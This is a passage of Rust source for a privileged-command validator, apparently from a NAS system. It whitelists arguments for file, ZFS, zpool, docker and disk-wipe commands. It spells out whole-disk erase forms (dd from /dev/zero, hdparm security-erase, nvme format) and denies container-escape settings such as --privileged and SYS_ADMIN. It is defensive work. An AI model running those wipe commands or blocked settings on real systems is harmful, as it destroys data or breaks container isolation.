    let (short_flags, short_vals, long_flags) = match program {
        "rm" => ("rf", "", &["one-file-system"][..]),
        "mv" => ("fn", "", &[][..]),
        "cp" => ("afpnrRP", "", &[][..]),
        "ln" => ("sfn", "", &[][..]),
        "chown" => ("Rh", "", &[][..]),
        "chmod" => ("R", "", &[][..]),
        "mkdir" => ("p", "m", &[][..]),
        "test" => ("efd", "", &[][..]),
        _ => ("", "", &[][..]),
    };
    let items = parse_opts(args, short_flags, short_vals, long_flags, &[])?;
    if program == "mkdir" {
        for mode in opt_values(&items, &["m"]) {
            if !(mode.len() == 3 || mode.len() == 4)
                || !mode.chars().all(|c| ('0'..='7').contains(&c))
            {
                return invalid("mkdir -m 权限模式必须是 3–4 位八进制数");
            }
        }
    }
    let pos = positionals(&items);
    match program {
        "chown" => {
            if pos.len() < 2 {
                return invalid("chown 需要属主与至少一个路径参数");
            }
            let owner = pos[0];
            if owner.starts_with('-')
                || !owner
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | ':' | '-'))
            {
                return invalid("chown 属主参数非法");
            }
            for p in &pos[1..] {
                if !allowed_mutable_path(p) && !allowed_config_chmod_path(p) {
                    return invalid(format!("路径 {p} 不在允许修改范围"));
                }
            }
        }
        "chmod" => {
            if pos.len() < 2 {
                return invalid("chmod 需要权限模式与至少一个路径参数");
            }
            let mode = pos[0];
            let octal_ok = (mode.len() == 3 || mode.len() == 4)
                && mode.chars().all(|c| ('0'..='7').contains(&c));
            let sym_ok = mode
                .chars()
                .all(|c| c.is_ascii_lowercase() || matches!(c, '+' | '-' | '=' | ','))
                && mode.chars().any(|c| matches!(c, '+' | '-' | '='));
            if !octal_ok && !sym_ok {
                return invalid("chmod 权限模式非法");
            }
            for p in &pos[1..] {
                if !allowed_mutable_path(p) && !allowed_config_chmod_path(p) {
                    return invalid(format!("路径 {p} 不在允许修改范围"));
                }
            }
        }
        "test" => {
            if pos.is_empty() || pos.len() > 2 || pos.iter().any(|p| !allowed_mutable_path(p)) {
                return invalid("test 路径参数不在允许检查范围");
            }
        }
        _ => {
            if pos.is_empty() {
                return invalid(format!("{program} 缺少路径参数"));
            }
            for p in &pos {
                if !allowed_mutable_path(p) {
                    return invalid(format!("路径 {p} 不在允许修改范围"));
                }
            }
        }
    }
    Ok(())
}

/// `dd` 通用入口：仅允许只读设备探测输出到 `/dev/null`，禁止通过 `Execute` 直接覆写块设备。
pub fn guard_dd(args: &[String]) -> Result<(), PrivError> {
    let mut of_seen = false;
    let mut if_seen = false;
    for a in args {
        if let Some(v) = a.strip_prefix("of=") {
            if v != "/dev/null" {
                return invalid("Execute 中 dd 的 of 仅允许 /dev/null（写盘请使用专用语义接口）");
            }
            of_seen = true;
        } else if let Some(v) = a.strip_prefix("if=") {
            if !clean_abs_path(v) {
                return invalid("dd if= 路径非法");
            }
            if !(v.starts_with("/dev/")
                || v.starts_with("/system-data/")
                || v.starts_with("/var/lib/linas/"))
            {
                return invalid("dd if= 来源不在允许范围");
            }
            if_seen = true;
        } else if let Some(v) = a
            .strip_prefix("bs=")
            .or_else(|| a.strip_prefix("count="))
            .or_else(|| a.strip_prefix("skip="))
            .or_else(|| a.strip_prefix("seek="))
        {
            if v.is_empty()
                || !v.chars().all(|c| c.is_ascii_digit())
                || v.parse::<u64>()
                    .map(|n| n > 4 * 1024 * 1024 * 1024)
                    .unwrap_or(true)
            {
                return invalid("dd bs/count/skip/seek 数值非法");
            }
        } else if !matches!(
            a.as_str(),
            "iflag=direct" | "iflag=count_bytes" | "conv=fsync" | "status=none"
        ) {
            return invalid(format!("dd 参数 {a} 不在白名单内"));
        }
    }
    if !if_seen || !of_seen {
        return invalid("dd 探测必须显式指定 if=... 与 of=/dev/null");
    }
    Ok(())
}

pub fn guard_wipe_args(program: &str, args: &[String]) -> Result<String, PrivError> {
    if !matches!(program, "dd" | "blkdiscard" | "hdparm" | "nvme") {
        return invalid("擦除程序仅允许 dd、blkdiscard、hdparm 或 nvme");
    }
    if args.len() > 16 || args.iter().any(|a| a.len() > 512 || a.contains('\0')) {
        return invalid("擦除参数非法");
    }
    let device_opt = args.iter().find_map(|a| a.strip_prefix("of=")).or_else(|| {
        args.iter()
            .rev()
            .find(|a| a.starts_with("/dev/"))
            .map(String::as_str)
    });
    let Some(device) = device_opt else {
        return invalid("缺少目标块设备");
    };
    let rest = device.strip_prefix("/dev/").unwrap_or("");
    let part_prefixes = ["/dev/sd", "/dev/vd", "/dev/hd", "/dev/xvd"];
    let non_partition = !part_prefixes.iter().any(|p| device.starts_with(p))
        || rest.chars().last().is_some_and(|c| c.is_ascii_alphabetic());
    let valid = [
        "/dev/sd",
        "/dev/nvme",
        "/dev/vd",
        "/dev/hd",
        "/dev/mmcblk",
        "/dev/xvd",
    ]
    .iter()
    .any(|p| device.starts_with(p))
        && !rest.contains('/')
        && rest.len() >= 2
        && rest.chars().all(|c| c.is_ascii_alphanumeric())
        && non_partition;
    if !valid {
        return invalid("目标必须是整块 /dev 磁盘设备");
    }
    match program {
        "dd" => {
            if !args.iter().any(|a| a == "if=/dev/zero")
                || !args.iter().any(|a| a == &format!("of={device}"))
            {
                return invalid("dd 擦除只允许 if=/dev/zero 与 of=/dev/<disk>");
            }
            for a in args {
                if let Some(v) = a
                    .strip_prefix("seek=")
                    .or_else(|| a.strip_prefix("count="))
                    .or_else(|| a.strip_prefix("bs="))
                {
                    if v.is_empty()
                        || !v
                            .chars()
                            .all(|c| c.is_ascii_digit() || c == 'M' || c == 'G' || c == 'K')
                    {
                        return invalid("dd 参数值非法");
                    }
                } else if !matches!(
                    a.as_str(),
                    "if=/dev/zero" | "conv=fsync" | "status=none" | "conv=notrunc,fsync"
                ) && !a.starts_with("of=")
                {
                    return invalid("dd 擦除参数白名单拒绝");
                }
            }
        }
        "blkdiscard" => {
            if args.iter().any(|a| {
                !matches!(a.as_str(), "--secure" | "-f" | "-z" | "--zeroout") && a != device
            }) {
                return invalid("blkdiscard 仅允许 --secure 或设备路径");
            }
        }
        "hdparm" => {
            // 允许的两种形态：
            // 1) ["--user-master", "u", "--security-set-pass", "<pw>", device]
            // 2) ["--user-master", "u", "--security-erase", "<pw>", device]
            if args.len() != 5 || args[0] != "--user-master" || args[1] != "u" || args[4] != device
            {
                return invalid(
                    "hdparm 仅允许 --user-master u --security-set-pass/--security-erase <pw> <device>",
                );
            }
            if !matches!(args[2].as_str(), "--security-set-pass" | "--security-erase") {
                return invalid("hdparm 仅允许 --security-set-pass 或 --security-erase");
            }
            let pw = &args[3];
            if pw.is_empty()
                || pw.starts_with('-')
                || pw.len() > 32
                || !pw
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
            {
                return invalid("hdparm 临时口令字符不合法");
            }
        }
        "nvme" => {
            if args.len() != 4
                || args[0] != "format"
                || args[1] != device
                || args[2] != "-s"
                || !matches!(args[3].as_str(), "1" | "2")
            {
                return invalid("nvme 仅允许 format <device> -s <1|2>");
            }
        }
        _ => {}
    }
    Ok(device.to_string())
}

fn valid_zfs_name(s: &str) -> bool {
    !s.is_empty()
        && !s.starts_with('-')
        && s.len() <= 1024
        && !s
            .split('/')
            .any(|seg| seg == ".." || seg.is_empty() && s.contains('/'))
        && s.chars().all(|c| {
            c.is_ascii_alphanumeric()
                || matches!(c, '.' | '_' | '-' | '/' | '@' | ':' | '%' | '+' | '*')
        })
}

fn valid_zfs_size(s: &str) -> bool {
    let digits = s.trim_end_matches(|c: char| {
        matches!(c, 'K' | 'M' | 'G' | 'T' | 'P' | 'k' | 'm' | 'g' | 't' | 'p')
    });
    !digits.is_empty()
        && digits.parse::<u64>().map(|v| v > 0).unwrap_or(false)
        && s.len() - digits.len() <= 1
}

fn valid_zfs_set_prop(key: &str, value: &str) -> bool {
    if value.is_empty()
        || value.contains('\0')
        || value.contains('\n')
        || value.contains('\'')
        || value.contains(' ')
    {
        return false;
    }
    match key {
        "mountpoint" => {
            value == "none"
                || value == "legacy"
                || (clean_abs_path(value)
                    && (value.starts_with("/mnt/") || value.starts_with("/system-data/")))
        }
        "keylocation" => {
            value == "prompt"
                || value
                    .strip_prefix("file://")
                    .map(|p| {
                        clean_abs_path(p)
                            && (p.starts_with("/run/linas/") || p.starts_with("/system-data/"))
                    })
                    .unwrap_or(false)
                || (clean_abs_path(value)
                    && (value.starts_with("/run/linas/") || value.starts_with("/system-data/")))
        }
        "compression" => {
            if matches!(
                value,
                "on" | "off" | "lzjb" | "lz4" | "zle" | "gzip" | "zstd" | "zstd-fast"
            ) {
                return true;
            }
            if let Some(n) = value.strip_prefix("gzip-") {
                return n
                    .parse::<u32>()
                    .map(|v| (1..=9).contains(&v))
                    .unwrap_or(false);
            }
            if let Some(n) = value.strip_prefix("zstd-") {
                return n
                    .parse::<u32>()
                    .map(|v| (1..=19).contains(&v))
                    .unwrap_or(false);
            }
            false
        }
        "readonly" => matches!(value, "on" | "off"),
        "atime" | "relatime" | "exec" | "dev" | "setuid" | "utf8only" | "xattr" => {
            matches!(value, "on" | "off")
        }
        "dedup" => matches!(value, "on" | "off" | "verify"),
        "sync" => matches!(value, "standard" | "always" | "disabled"),
        "snapdir" => matches!(value, "hidden" | "visible"),
        "sharenfs" | "sharesmb" => {
            value
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | ':' | '/' | '.' | ','))
                && value.len() <= 128
        }
        "primarycache" | "secondarycache" => matches!(value, "all" | "none" | "metadata"),
        "logbias" => matches!(value, "latency" | "throughput"),
        "quota" | "refquota" | "reservation" | "refreservation" => {
            value == "none" || valid_zfs_size(value)
        }
        "volsize" => valid_zfs_size(value),
        "recordsize" | "special_small_blocks" => valid_zfs_size(value),
        "normalization" => matches!(value, "off" | "formD" | "formKC" | "formC"),
        "casesensitivity" => matches!(value, "on" | "off" | "mixed"),
        "acltype" => matches!(value, "off" | "posix" | "nfsv4"),
        "aclmode" => matches!(value, "discard" | "groupmask" | "passthrough"),
        "aclinherit" => matches!(value, "discard" | "noallow" | "restricted" | "passthrough"),
        "encryption" => matches!(
            value,
            "on" | "off" | "aes-128-ccm" | "aes-256-ccm" | "aes-128-gcm" | "aes-256-gcm"
        ),
        "keyformat" => matches!(value, "passphrase" | "raw" | "hex"),
        _ => false,
    }
}

fn valid_zfs_list_prop(v: &str) -> bool {
    !v.is_empty()
        && v.split(',').all(|p| {
            !p.is_empty()
                && p.chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-'))
        })
}

fn validate_zfs_opt_value(sub: &str, opt: char, val: &str) -> Result<(), PrivError> {
    let ok = match opt {
        'o' if matches!(sub, "list" | "get") => valid_zfs_list_prop(val),
        'o' => val
            .split_once('=')
            .map(|(k, v)| valid_zfs_set_prop(k, v))
            .unwrap_or(false),
        't' => {
            !val.is_empty()
                && val
                    .split(',')
                    .all(|t| matches!(t, "filesystem" | "snapshot" | "bookmark" | "volume" | "all"))
        }
        's' | 'S' => {
            !val.is_empty()
                && val
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        }
        'd' => val
            .parse::<u32>()
            .map(|n| (1..=64).contains(&n))
            .unwrap_or(false),
        'i' | 'I' => valid_zfs_name(val),
        _ => false,
    };
    if ok {
        Ok(())
    } else {
        invalid(format!("zfs 子命令 {sub} 的选项 -{opt} 值 {val} 不被允许"))
    }
}

pub fn guard_zfs(args: &[String], allow_receive: bool) -> Result<(), PrivError> {
    let sub = args.first().map(String::as_str).unwrap_or("");
    let (flag_chars, val_chars): (&str, &str) = match sub {
        "list" => ("HpPr", "o t s S d"),
        "get" => ("HprP", "o t s S"),
        "create" => ("p", "o"),
        "clone" => ("", "o"),
        "set" | "bookmark" | "promote" | "change-key" => ("", ""),
        "snapshot" | "rollback" | "destroy" => ("r", ""),
        "send" => ("RpwPLveDcF", "i I"),
        "receive" | "recv" if allow_receive => ("Fdus", "o"),
        "hold" | "release" | "mount" | "load-key" | "unload-key" => ("r", ""),
        "unmount" => ("rf", ""),
        "rename" => ("p", ""),
        _ => {
            return invalid(format!(
                "zfs 子命令 {sub} 不在白名单内（receive 仅允许在受控复制管道/远端中执行）"
            ));
        }
    };
    let val_flags: Vec<char> = val_chars
        .split_whitespace()
        .filter_map(|s| s.chars().next())
        .collect();
    let mut positionals: Vec<String> = Vec::new();
    let mut i = 1usize;
    while i < args.len() {
        let a = &args[i];
        if a.contains('\0') {
            return invalid("zfs 参数包含 NUL");
        }
        if a == "--" {
            for rest in &args[i + 1..] {
                positionals.push(rest.clone());
            }
            break;
        }
        if a.starts_with('-') {
            if a == "-" || a.starts_with("--") {
                return invalid(format!("zfs 不支持该选项形式: {a}"));
            }
            let body = &a[1..];
            let mut consumed = 1usize;
            for (idx, ch) in body.char_indices() {
                if flag_chars.contains(ch) {
                    continue;
                }
                if val_flags.contains(&ch) {
                    let attached = &body[idx + ch.len_utf8()..];
                    let value = if !attached.is_empty() {
                        consumed = 1;
                        attached.to_string()
                    } else {
                        let Some(next) = args.get(i + 1) else {
                            return invalid(format!("zfs 选项 -{ch} 缺少参数值"));
                        };
                        if next.starts_with('-') || next.is_empty() {
                            return invalid(format!("zfs 选项 -{ch} 的参数值非法: {next}"));
                        }
                        consumed = 2;
                        next.clone()
                    };
                    validate_zfs_opt_value(sub, ch, &value)?;
                    break;
                }
                return invalid(format!("zfs 子命令 {sub} 的选项 {a} 不在白名单内"));
            }
            i += consumed;
            continue;
        }
        positionals.push(a.clone());
        i += 1;
    }

    match sub {
        "list" => {
            for p in &positionals {
                if !valid_zfs_name(p) {
                    return invalid(format!("zfs list 目标 {p} 非法"));
                }
            }
        }
        "set" => {
            if positionals.len() < 2 {
                return invalid("zfs set 至少需要 key=value 和目标数据集");
            }
            let last = positionals.last().map(String::as_str).unwrap_or("");
            if !valid_zfs_name(last) {
                return invalid("zfs set 目标数据集名非法");
            }
            for p in &positionals[..positionals.len() - 1] {
                for item in p.split(',') {
                    let Some((k, v)) = item.split_once('=') else {
                        return invalid("zfs set 属性必须为 key=value");
                    };
                    if !valid_zfs_set_prop(k, v) {
                        return invalid(format!("zfs set 属性 {k} 不被允许或值非法"));
                    }
                }
            }
        }
        "hold" | "release" => {
            if positionals.len() < 2 {
                return invalid("zfs hold/release 需要标签与目标");
            }
            if !positionals[0]
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
            {
                return invalid("zfs hold/release 标签非法");
            }
            for p in &positionals[1..] {
                if !valid_zfs_name(p) {
                    return invalid(format!("zfs 参数 {p} 非法"));
                }
            }
        }
        "clone" | "rename" => {
            if positionals.len() != 2 || !positionals.iter().all(|p| valid_zfs_name(p)) {
                return invalid(format!("zfs {sub} 必须恰好两个合法对象名"));
            }
        }
        _ => {
            if positionals.is_empty()
                || positionals.len() > 3
                || !positionals.iter().all(|p| valid_zfs_name(p))
            {
                return invalid(format!("zfs {sub} 目标对象参数数量或格式非法"));
            }
        }
    }
    Ok(())
}

fn valid_zpool_name(s: &str) -> bool {
    !s.is_empty()
        && s.len() <= 128
        && !s.starts_with('-')
        && !s.starts_with('.')
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

fn valid_zpool_pool_prop(k: &str, v: &str) -> bool {
    match k {
        "autotrim" | "autoexpand" => matches!(v, "on" | "off"),
        "ashift" => v
            .parse::<u32>()
            .map(|n| (9..=16).contains(&n))
            .unwrap_or(false),
        _ => false,
    }
}

fn valid_zpool_positional(s: &str, allow_vdev_keyword: bool) -> bool {
    if allow_vdev_keyword
        && matches!(
            s,
            "mirror"
                | "raidz1"
                | "raidz2"
                | "raidz3"
                | "log"
                | "cache"
                | "special"
                | "dedup"
                | "spare"
        )
    {
        return true;
    }
    if let Some(dev) = s.strip_prefix("/dev/") {
        return !dev.is_empty() && clean_abs_path(s) && !s.contains("@");
    }
    valid_zpool_name(s)
}

pub fn guard_zpool(args: &[String]) -> Result<(), PrivError> {
    let sub = args.first().map(String::as_str).unwrap_or("");
    let (flag_chars, val_chars): (&str, &str) = match sub {
        "list" => ("HpP", "o T"),
        "get" => ("Hp", "o"),
        "status" => ("PpvxcDL", "T"),
        "iostat" => ("Hpv", ""),
        "scrub" => ("s", ""),
        "checkpoint" => ("d", ""),
        "resume" => ("", ""),
        "create" => ("n", "m O o"),
        "add" => ("n", ""),
        "remove" | "export" | "destroy" | "clear" | "trim" => ("", ""),
        "import" => ("f", ""),
        "replace" | "attach" | "detach" | "online" | "offline" => ("", ""),
        "set" => ("", ""),
        _ => return invalid(format!("zpool 子命令 {sub} 不在白名单内")),
    };
    let val_flags: Vec<char> = val_chars
        .split_whitespace()
        .filter_map(|s| s.chars().next())
        .collect();
    let mut positionals: Vec<String> = Vec::new();
    let mut i = 1usize;
    while i < args.len() {
        let a = &args[i];
        if a.contains('\0') {
            return invalid("zpool 参数包含 NUL");
        }
        if a == "--" {
            for rest in &args[i + 1..] {
                positionals.push(rest.clone());
            }
            break;
        }
        if a.starts_with('-') {
            if a == "-" || a.starts_with("--") {
                return invalid(format!("zpool 不支持该选项形式: {a}"));
            }
            let body = &a[1..];
            let mut consumed = 1usize;
            for (idx, ch) in body.char_indices() {
                if flag_chars.contains(ch) {
                    continue;
                }
                if val_flags.contains(&ch) {
                    let attached = &body[idx + ch.len_utf8()..];
                    let value = if !attached.is_empty() {
                        consumed = 1;
                        attached.to_string()
                    } else {
                        let Some(next) = args.get(i + 1) else {
                            return invalid(format!("zpool 选项 -{ch} 缺少参数值"));
                        };
                        if next.starts_with('-') || next.is_empty() {
                            return invalid(format!("zpool 选项 -{ch} 的参数值非法: {next}"));
                        }
                        consumed = 2;
                        next.clone()
                    };
                    let ok = match ch {
                        'o' if matches!(sub, "list" | "get") => valid_zfs_list_prop(&value),
                        'o' => value
                            .split_once('=')
                            .map(|(k, v)| valid_zpool_pool_prop(k, v))
                            .unwrap_or(false),
                        'O' => value
                            .split_once('=')
                            .map(|(k, v)| valid_zfs_set_prop(k, v))
                            .unwrap_or(false),
                        'm' => {
                            clean_abs_path(&value) && value.starts_with("/mnt/") && value != "/mnt"
                        }
                        'T' => {
                            value == "numeric"
                                || value == "iso"
                                || value
                                    .chars()
                                    .all(|c| c.is_ascii_digit() || c == '-' || c == ':')
                        }
                        _ => false,
                    };
                    if !ok {
                        return invalid(format!("zpool {sub} 选项 -{ch} 值 {value} 不被允许"));
                    }
                    break;
                }
                return invalid(format!("zpool 子命令 {sub} 的选项 {a} 不在白名单内"));
            }
            i += consumed;
            continue;
        }
        positionals.push(a.clone());
        i += 1;
    }

    if sub == "set" {
        if positionals.len() != 2 || !valid_zpool_name(&positionals[1]) {
            return invalid("zpool set 参数必须为单个属性与池名");
        }
        let Some((k, v)) = positionals[0].split_once('=') else {
            return invalid("zpool set 属性必须为 key=value");
        };
        if !valid_zpool_pool_prop(k, v) {
            return invalid(format!("zpool set 属性 {k} 不允许或值非法"));
        }
        return Ok(());
    }
    let min_pos = match sub {
        "list" | "status" | "iostat" | "import" => 0,
        "replace" => 3,
        _ => 1,
    };
    if positionals.len() < min_pos {
        return invalid(format!("zpool {sub} 位置参数不足"));
    }
    for p in &positionals {
        if !valid_zpool_positional(p, matches!(sub, "create" | "add")) {
            return invalid(format!("zpool 参数 {p} 非法"));
        }
    }
    Ok(())
}

pub fn guard_docker(args: &[String]) -> Result<(), PrivError> {
    if args.is_empty() {
        return invalid("docker 缺少子命令");
    }
    if args[0].starts_with('-') {
        return invalid("docker 不允许全局前置选项（如 --context/-H 远程守护进程）");
    }
    let sub = args[0].as_str();
    match sub {
        "info" | "version" | "ps" | "images" | "inspect" | "logs" | "pull" | "rmi" | "rm"
        | "stop" | "start" | "restart" | "kill" | "events" | "logout" | "tag" => Ok(()),
        "login" => {
            if args
                .iter()
                .any(|a| a == "-p" || a == "--password" || a.starts_with("--password="))
            {
                return invalid("docker login 禁止命令行明文口令（必须使用 --password-stdin）");
            }
            Ok(())
        }
        "image" | "container" | "builder" | "network" => {
            let action = args.get(1).map(String::as_str).unwrap_or("");
            if matches!(action, "prune" | "ls" | "inspect") {
                Ok(())
            } else {
                invalid(format!("docker {sub} 子操作 {action} 不在白名单内"))
            }
        }
        "volume" => {
            let action = args.get(1).map(String::as_str).unwrap_or("");
            if matches!(action, "ls" | "inspect") {
                Ok(())
            } else {
                invalid("docker volume 仅允许 ls/inspect")
            }
        }
        "compose" => guard_docker_compose(&args[1..]),
        "run" | "create" => guard_docker_run(args),
        _ => invalid(format!("docker 子命令 {sub} 不在白名单内")),
    }
}

fn guard_docker_compose(args: &[String]) -> Result<(), PrivError> {
    // 只解析 `up`/`down` 等子操作之前的 compose 全局选项，子操作之后是子命令自身选项。
    let mut i = 0usize;
    let mut action: Option<&str> = None;
    while i < args.len() {
        let a = args[i].as_str();
        if let Some(rest) = a.strip_prefix("-f=").or_else(|| a.strip_prefix("--file=")) {
            check_compose_file(rest)?;
            i += 1;
        } else if a == "-f" || a == "--file" {
            let Some(v) = args.get(i + 1) else {
                return invalid("docker compose -f 缺少文件路径");
            };
            check_compose_file(v)?;
            i += 2;
        } else if a.starts_with("-f") && a.len() > 2 && !a.starts_with("--") {
            check_compose_file(&a[2..])?;
            i += 1;
        } else if let Some(rest) = a
            .strip_prefix("--project-name=")
            .or_else(|| a.strip_prefix("-p="))
        {
            check_compose_project(rest)?;
            i += 1;
        } else if a == "-p" || a == "--project-name" {
            let Some(v) = args.get(i + 1) else {
                return invalid("docker compose -p 缺少项目名");
            };
            check_compose_project(v)?;
            i += 2;
        } else if a.starts_with("-p") && a.len() > 2 && !a.starts_with("--") {
            check_compose_project(&a[2..])?;
            i += 1;
        } else if a.starts_with('-') {
            return invalid(format!("docker compose 全局选项 {a} 不在白名单内"));
        } else {
            action = Some(a);
            i += 1;
            break;
        }
    }
    let Some(action) = action else {
        return invalid("docker compose 缺少子操作");
    };
    if !matches!(
        action,
        "up" | "down" | "restart" | "ps" | "logs" | "pull" | "stop" | "start"
    ) {
        return invalid(format!("docker compose 子操作 {action} 不在白名单内"));
    }
    // 校验子操作剩余参数：允许已知安全子命令选项（-d、--remove-orphans、--format、--tail 等）
    while i < args.len() {
        let a = args[i].as_str();
        match a {
            "-d" | "--remove-orphans" | "--no-color" | "--build" | "--force-recreate"
            | "--detach" | "--no-deps" => i += 1,
            "--format" | "-f" => {
                i += 2;
                if i > args.len() {
                    return invalid("compose --format 缺少参数");
                }
            }
            "--tail" | "-n" => {
                let Some(v) = args.get(i + 1) else {
                    return invalid("compose --tail 缺少参数");
                };
                if !(v.chars().all(|c| c.is_ascii_digit()) || v == "all") {
                    return invalid("compose --tail 参数非法");
                }
                i += 2;
            }
            "json" => i += 1,
            _ if action == "logs"
                && !a.starts_with('-')
                && a.chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.')) =>
            {
                i += 1
            }
            _ => return invalid(format!("docker compose {action} 参数 {a} 不在白名单内")),
        }
    }
    Ok(())
}

fn check_compose_file(f: &str) -> Result<(), PrivError> {
    if !(f.starts_with("/system-data/compose/") || f.starts_with("/var/lib/linas/compose/"))
        || !f.ends_with(".yml")
        || f.contains("..")
    {
        return invalid("docker compose -f 仅允许 /system-data/compose/ 下的编排文件");
    }
    Ok(())
}

fn check_compose_project(p: &str) -> Result<(), PrivError> {
    if p.is_empty()
        || p.len() > 64
        || !p
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-' || c == '_')
    {
        return invalid("docker compose -p 项目名不合法");
    }
    Ok(())
}

fn safe_bind_source(src: &str) -> bool {
    if src.is_empty() || src.contains("..") || src.contains('\0') {
        return false;
    }
    if src.starts_with('/') {
        return (src.starts_with("/system-data/") || src.starts_with("/mnt/"))
            && src != "/system-data"
            && src != "/mnt";
    }
    src.chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
        && !src.starts_with('.')
}

fn check_docker_option(key: &str, val: Option<&str>) -> Result<(), PrivError> {
    let raw = key.trim_start_matches('-');
    let k = match raw {
        "p" => "publish",
        "v" => "volume",
        "e" => "env",
        "w" => "workdir",
        other => other,
    };
    if val.is_none() {
        if k == "privileged" {
            return invalid("docker run/create 禁止 --privileged");
        }
        if !matches!(
            k,
            "d" | "detach"
                | "i"
                | "interactive"
                | "t"
                | "tty"
                | "rm"
                | "read-only"
                | "init"
                | "create"
        ) {
            return invalid(format!("docker run/create 布尔选项 {key} 不在白名单内"));
        }
        return Ok(());
    }
    let v = val.unwrap_or("");
    if v.is_empty() || v.contains('\0') {
        return invalid(format!("docker 选项 {key} 值为空或含非法字符"));
    }
    match k {
        "pid" | "ipc" | "uts" | "userns" => {
            return invalid(format!("docker 命名空间 {k} 不允许指定（尤其 host）"));
        }
        "network" | "net" if v == "host" => {
            return invalid("docker 容器禁止 --network=host（避免暴露宿主回环服务）");
        }
        "cap-add" => {
            let cap = v.to_ascii_uppercase();
            if matches!(
                cap.as_str(),
                "ALL"
                    | "SYS_ADMIN"
                    | "SYS_MODULE"
                    | "SYS_RAWIO"
                    | "SYS_PTRACE"
                    | "SYS_BOOT"
                    | "DAC_OVERRIDE"
                    | "MKNOD"
            ) {
                return invalid(format!("docker --cap-add 高危能力被拒绝: {cap}"));
            }
        }
        "security-opt" => {
            let lower = v.to_ascii_lowercase();
            if lower.contains("unconfined") || lower.starts_with("label=disable") {
                return invalid("docker --security-opt 禁止 unconfined / label=disable");
            }
            if !(lower.starts_with("no-new-privileges")
                || lower.starts_with("seccomp=")
                || lower.starts_with("apparmor="))
            {
                return invalid("docker --security-opt 仅允许 no-new-privileges/seccomp/apparmor");
            }
        }
        "volume" => {
            let src = v.split(':').next().unwrap_or("");
            if !safe_bind_source(src) {
                return invalid(format!("docker -v 源路径不允许: {src}"));
            }
        }
        "mount" => {
            let mut src = None;
            let mut kind = None;
            for part in v.split(',') {
                if let Some((mk, mv)) = part.split_once('=') {
                    match mk {
                        "type" => kind = Some(mv),
                        "source" | "src" => src = Some(mv),
                        _ => {}
                    }
                }
            }
            let kind = kind.unwrap_or("");
            if !matches!(kind, "bind" | "volume" | "tmpfs") {
                return invalid("docker --mount type 仅允许 bind/volume/tmpfs");
            }
            if kind == "bind" && !src.is_some_and(safe_bind_source) {
                return invalid("docker --mount type=bind 的 source 不在允许的数据目录内");
            }
        }
        "device" => {
            let host_dev = v.split(':').next().unwrap_or("");
            if !(host_dev.starts_with("/dev/dri/") || host_dev.starts_with("/dev/snd/")) {
                return invalid("docker --device 仅允许 /dev/dri/ 与 /dev/snd/ 设备透传");
            }
        }
        "gpus" => {
            let ok = v.strip_prefix("device=").is_some_and(|ids| {
                !ids.is_empty()
                    && ids
                        .split(',')
                        .all(|id| !id.is_empty() && id.chars().all(|c| c.is_ascii_digit()))
            });
            if !ok {
                return invalid("docker --gpus 仅允许 device=<数字索引>");
            }
        }
        "tmpfs" => {
            let mp = v.split(':').next().unwrap_or("");
            if mp.is_empty() || mp == "/" || !(mp.starts_with('/') && !mp.contains("..")) {
                return invalid("docker --tmpfs 挂载点不合法");
            }
        }
        "runtime" => {
            if !matches!(v, "runc" | "io.containerd.runc.v2" | "nvidia") {
                return invalid("docker --runtime 不在允许列表内");
            }
        }
        // 显式白名单的常规容器运行参数
        "name" | "restart" | "label" | "pids-limit" | "cap-drop" | "memory" | "memory-swap"
        | "cpus" | "ip" | "hostname" | "entrypoint" | "user" | "workdir" | "publish" | "env"
        | "add-host" | "dns" | "shm-size" | "ulimit" | "health-cmd" | "health-interval"
        | "health-retries" | "health-timeout" | "log-driver" | "log-opt" | "group-add"
        | "context" => {
            // context 只允许默认本机 context（不能指向远程 docker host）
            if k == "context" && !matches!(v, "default" | "moby") {
                return invalid("docker --context 仅允许本机 default");
            }
        }
        _ => return invalid(format!("docker run/create 选项 {key} 不在白名单内")),
    }
    Ok(())
}

fn guard_docker_run(args: &[String]) -> Result<(), PrivError> {
    // docker run [options] IMAGE [COMMAND...]：遇到第一个非选项位置参数（镜像名）后停止解析 docker 选项。
    let mut i = 1usize;
    let mut image: Option<&str> = None;
    const SHORT_VALS: &str = "pvew";
    while i < args.len() {
        let a = args[i].as_str();
        if a == "--" {
            i += 1;
            if i < args.len() {
                image = Some(args[i].as_str());
                i += 1;
            }
            break;
        }
        if a.starts_with("--") {
            let body = &a[2..];
            if let Some((k, v)) = body.split_once('=') {
                check_docker_option(k, Some(v))?;
                i += 1;
            } else {
                // 判断是否无值布尔选项：已知布尔集合之外一律按带值处理
                let is_bool = matches!(
                    body,
                    "privileged"
                        | "detach"
                        | "interactive"
                        | "tty"
                        | "rm"
                        | "read-only"
                        | "init"
                        | "create"
                );
                if is_bool {
                    check_docker_option(body, None)?;
                    i += 1;
                } else {
                    let Some(v) = args.get(i + 1) else {
                        return invalid(format!("docker 选项 --{body} 缺少值"));
                    };
                    check_docker_option(body, Some(v.as_str()))?;
                    i += 2;
                }
            }
            continue;
        }
        if a.starts_with('-') && a.len() >= 2 {
            let body = &a[1..];
            // 粘连带值短选项如 -p8080:80 / -eFOO=bar / -v/src:/dst
            let mut chars = body.chars();
            let first = chars.next().unwrap_or_default();
            if SHORT_VALS.contains(first) {
                let attached = chars.as_str();
                if !attached.is_empty() {
                    check_docker_option(&first.to_string(), Some(attached))?;
                    i += 1;
                } else {
                    let Some(v) = args.get(i + 1) else {
                        return invalid(format!("docker 选项 -{first} 缺少值"));
                    };
                    check_docker_option(&first.to_string(), Some(v.as_str()))?;
                    i += 2;
                }
                continue;
            }
            if body.chars().all(|c| "dit".contains(c)) {
                check_docker_option(body, None)?;
                i += 1;
                continue;
            }
            return invalid(format!("docker 短选项 -{body} 不在白名单内"));
        }
        image = Some(a);
        i += 1;
        break;
    }
